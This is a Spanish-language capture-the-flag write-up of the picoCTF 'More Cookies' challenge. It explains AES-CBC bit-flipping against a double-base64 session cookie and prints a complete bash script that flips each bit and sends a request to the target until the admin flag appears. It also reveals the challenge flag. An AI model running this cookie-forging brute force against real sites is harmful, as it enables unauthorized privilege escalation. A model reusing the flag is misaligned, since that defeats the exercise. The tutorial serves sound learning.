Este lab es bastante dificil. Estuve varios dias y me lei varios writeups, la mayoria se apoyaron en otros writeups o scripts. Yo quise hacer el mio propio.

El lab nos presenta con una web que solo tiene una cookie. Se supone que es un CBC (*Cipher Block Chaining*) y con este ciphertext se evalua si sos admin o no. Si sos admin te muestra la flag.

Veamos el token este (lo encontramos en las cookies, con nombre auth_name)
```
Tnd3L3loTUovYjJoVXhiRHdxcjY0anFwWnlUdEk1aS9Fd0hDMUV2U3JTZ3JRdFBYS1p3eGpJU2Nha3FlZytCU3VZSlpmQnE4M0crMUZPZXhCQkZVVkhubS9sQ3JjQ3dWWCtRanRJQUJ4VmdnVHJKMzEwdXZaTHhtNHNlS3ZoazM=
```

A simple vista parece un base64 y estamos en lo correcto. Lo desencodeamos 
```
Bash:

echo 'Tnd3L3loTUovYjJoVXhiRHdxcjY0anFwWnlUdEk1aS9Fd0hDMUV2U3JTZ3JRdFBYS1p3eGpJU2Nha3FlZytCU3VZSlpmQnE4M0crMUZPZXhCQkZVVkhubS9sQ3JjQ3dWWCtRanRJQUJ4VmdnVHJKMzEwdXZaTHhtNHNlS3ZoazM=' | base64 -d

Obtenemos:

Nww/yhMJ/b2hUxbDwqr64jqpZyTtI5i/EwHC1EvSrSgrQtPXKZwxjIScakqeg+BSuYJZfBq83G+1FOexBBFUVHnm/lCrcCwVX+QjtIABxVggTrJ310uvZLxm
```

Parece que esto tampoco es el ciphertext, como lo se? la verdad no lo sabia, leyendo un writeup vi que decia que estaba encodeado en base64 dos veces. Averiguando con chatgpt parece ser que el ciphertext tiene que tener formato de binario y esto que vemos aca tiene formato ASCII/text

Como podemos saberlo? con el comando type, si guardamos el resultado del primer desencodeo en un archivo y ponemos 
```
type <nombre_archivo>
```
nos dira el tipo. Nosotros buscamos que el tipo sea *data*

Si lo volvemos a desencodear obtenemos

```
7
 ?�     ���S�ª��:�g$�#����Kҭ(+B��)�1���jJ���R��Y|␦��o��TTy��P�p,_�#���X N�w�K�d�f�Ǌ�7x
```

Algo que ya parece ser binario y vemos que el tipo es data. Por ende aca tenemos nuestro ciphertext

**Ahora tratemos de entender esto del bitflip, el cbc y la encriptacion AES. Primero entendamos que es esto del encriptado con CBC.**

CBC no es un metodo de encriptacion es simplemente una formula para mezclar cosas. El CBC se puede usar con distintos metodos de encriptacion. AES es un metodo para encriptar 16 bytes, ni mas ni menos. Encripta 16 bytes y devuelve 16 bytes. De aca surge el problema: Si tenemos un mensaje mas largo, como lo cirframos? -> CBC

Para metodos de encriptacion en la que cifren un determinado numero de bytes y devuelvan el mismo numero de bytes el cbc sirve para ir encriptando de a bloques y extender el encriptado a frases o textos mas largos.

El texto cifrado con aes cbc se forma de bloques de 16bytes cada uno, si el texto a cifrar tiene menos se rellena hasta ser 16 bytes. A partir de ahora lo que llamemos bloques son un conjunto de 16 bytes

La formula de encriptacion AES-CBC seria algo asi
```
C[i] = E(k,P[i]) XOR C[i-1] -> donde C[-1] va a ser IV (un bloque de 16bytes generado por nosotros)

C[i] es un bloque del texto cifrado
E es la formula de enciptacion AES
k es la key para encriptar
P[i] es un bloque del texto plano
```
Y para desencriptar
```
P[i] = D(k,C[i]) XOR C[i-1] -> con C[-1]=IV
```

Aca se hace evidente (prestando mucha atencion y pensandolo bien) que si modificamos el bloque anterior del texto cifrado estaremos afectando el texto plano.

Algo a tener en cuenta es que el CBC es vulnerable pero solo si no se valida la integridad o se confia en un token que pueda ser modificado. 
![[Pasted image 20260209203549.png]]

XOR es una operación que compara bits y devuelve 1 solo si son distintos.
ejemplo:
```
A = 0x54   → 01010100   ('T')
B = 0x20   → 00100000
-------------------
A XOR B    → 01110100   = 0x74 ('t')
```

Por ende pongamos el ejemplo de que el texto plano es admin=0 entonces podriamos modificar el bloque correcto de forma tal que al hacer el XOR el bloque P en el que se encuentre admin=0 cambie a admin=1, otorgando permisos.

Ahora cual es el problema de esto, nosotros no tenemos ni idea de cual es el texto plano de fondo en la cookie y tampoco podemos intuir que donde esta esa validación de admin. Nomas (por leer writeups) nos apoyamos en la idea de que en algun lado hay un admin=0, es decir que el valor de esta propiedad está almacenado en un solo bit.
```
Pi'[j] = D(Ci)[0] XOR Ci-1'[j]
       = D(Ci)[j] XOR (Ci-1[j] XOR 01)
       = (D(Ci)[j] XOR Ci-1[j]) XOR 01
       = Pi[j] XOR 01
Donde Pi'[j] es el bloque i modificado en la posicion y Ci-1' es el ciphertext modificado en la posicion j
```
Con esta formula vemos que hacer XOR con el bloque anterior del ciphertext modificado es lo mismo que hacer un XOR con el texto plano en la posicion j. **No dependemos de saber la key ni del texto desencriptado**


Con esto en mente podriamos hacer un bruteforce de forma que vayamos modificando byte por byte con un XOR 01 y pegandole a la web con cada cookie distinta hasta que nos de la flag. Estariamos haciendo un prueba y error hasta modificar el byte correcto.

La idea es que le pasamos como parametro la url y automaticamente busca la cookie y comienza a flipear bit a bit. Por cada cookie que forma hace una request buscando la flag.

```
#!/usr/bin/env bash
# Esto es para configuración, -e sale del script si algo falla, -u si algo no está definido #tira error, pipefail si falla algo en un pipe (ej: curl ... | grep ... ) falla todo
set -euo pipefail

url="${1:?Uso: $0 <url>}"
# Creamos archivo temporal para almacenar la cookie
jar="$(mktemp)"
trap 'rm -f "$jar"' EXIT

echo "[*] Fetch inicial para obtener cookies..." >&2

# Guardar cookies siguiendo redirects
curl -s -L -c "$jar" -b "$jar" "$url" -o /dev/null

auth_cookie="$(awk '$6=="auth_name"{print $7}' "$jar" | tail -n 1 | tr -d '\r\n')"
if [[ -z "${auth_cookie:-}" ]]; then
  echo "[!] No se encontró auth_name en cookie-jar. Dump del jar:" >&2
  cat "$jar" >&2
  exit 1
fi

echo "[*] auth_name capturada (len=${#auth_cookie})" >&2

# Función que valida si la cookie es correcta (admin=1)
check() {
  local cookie="$1"
  local body flag

  body="$(curl -sS -L --max-redirs 5 \
      --connect-timeout 3 --max-time 6 \
      -H "Cookie: auth_name=$cookie" \
      "$url" || true)"

  flag="$(grep -o 'picoCTF{[^}]*}' <<<"$body" | head -n 1)"

  if [[ -n "$flag" ]]; then
    echo
    echo "FLAG ENCONTRADA:"
    echo "$flag"
    echo
    return 0
  fi

  return 1
}
echo "[*] Decodificando doble base64 -> hex..." >&2

# Decodificamos la cookie (lo pasamos a hex porque bash no trabaja bien con binarios/data)
if ! hex="$(printf "%s" "$auth_cookie" | base64 -d 2>/dev/null | base64 -d 2>/dev/null | xxd -p -c 1 | tr -d '\n')"; then
  echo "[!] Falló base64 -d dos veces. Posible cookie con caracteres raros / URL-encoding / padding." >&2
  echo "[!] auth_cookie raw: $auth_cookie" >&2
  exit 1
fi

# Vemos la cantidad de iteraciones
len=$(( ${#hex} / 2 ))
total=$(( len * 8 ))
echo "[*] Bytes=$len -> intentos=$total" >&2


# Bitflip: Recorre byte a byte
for ((byte=0; byte<len; byte++)); do
  # Me quedo con 2 hex porque corresponden a un byte u 8 bits, ej: ab -> 10101011
  bhex="${hex:$((byte*2)):2}" 
  # Esto transforma el byte en decimal
  bdec=$((16#$bhex)) 

# Por cada byte recorro bit a bit
  for bit in {0..7}; do
# (1 << bit) -> crea una mascara con un bit prendido, ej: bit=1 -> 00000010
# ^ XOR: Si son diferentes -> 1, si son iguales -> 0
# Esta primer linea hacer un XOR bit a bit del byte original
    flipped=$(( bdec ^ (1 << bit) ))
#Convierte el número decimal a hex de 2 dígitos
    fhex=$(printf "%02x" "$flipped")
#Acá solo cambiamos el byte modificado y dejamos el resto del token intacto
    modified_hex="${hex:0:$((byte*2))}${fhex}${hex:$((byte*2+2))}"

# Encodeo nuevamente para formar la cookie
    encoded=$(
      printf "%s" "$modified_hex" \
      | xxd -r -p \
      | base64 | tr -d '\n' \
      | base64 | tr -d '\n'
    )
# Hago el check pegando a la url
    if check "$encoded"; then
      echo >&2
      echo "Byte: $byte  Bit: $bit" >&2
      echo "Original: $bhex ($bdec)  -> Flipped: $fhex ($flipped)" >&2
      echo "Cookie: $encoded"
      exit 0
    fi
  done
done

echo >&2
echo "❌ No se encontró la flag" >&2
```



Este script lo arme en bash basandome en uno de un [writeup](https://github.com/HHousen/PicoCTF-2021/blob/master/Web%20Exploitation/More%20Cookies/improved_script.py) hecho en python. Decidí hacerlo en bash para reforzar bash scripting y no copiar y pegar el script en python. Descubrí que curl no se lleva muy bien con los redirects y que bash no se lleva muy bien con los binarios. La verdad pensé que iba a ser mucho mas lento en comparación con python pero resultó ir bastante rápido este script, probé el del writeup y casi que no hay diferencia de tiempo.

Con esto encontramos la flag
```
picoCTF{cO0ki3s_yum_b256aa01}


Byte: 9  Bit: 0
Original: 07 (7)  -> Flipped: 06 (6)
```

**Aclaración**: Este script funciona únicamente porque suponemos que la propiedad admin que viaja encriptada tiene como valor 0 o 1 y este valor esta almacenado en un solo bit. Si el valor estuviera en mas bits, como por ejemplo que el valor fuera el string true o false, el script tendría que ser mas complejo ya que tendriamos que flipear muchos mas bytes y probar mas combinaciones lo que lo hace prácticamente imposible de adivinar por fuerza bruta. 
En los casos mas realistas esto del bitflip se suele hacer con información previa, saber mas o menos como se ve  la propiedad o saber exactamente que valores toma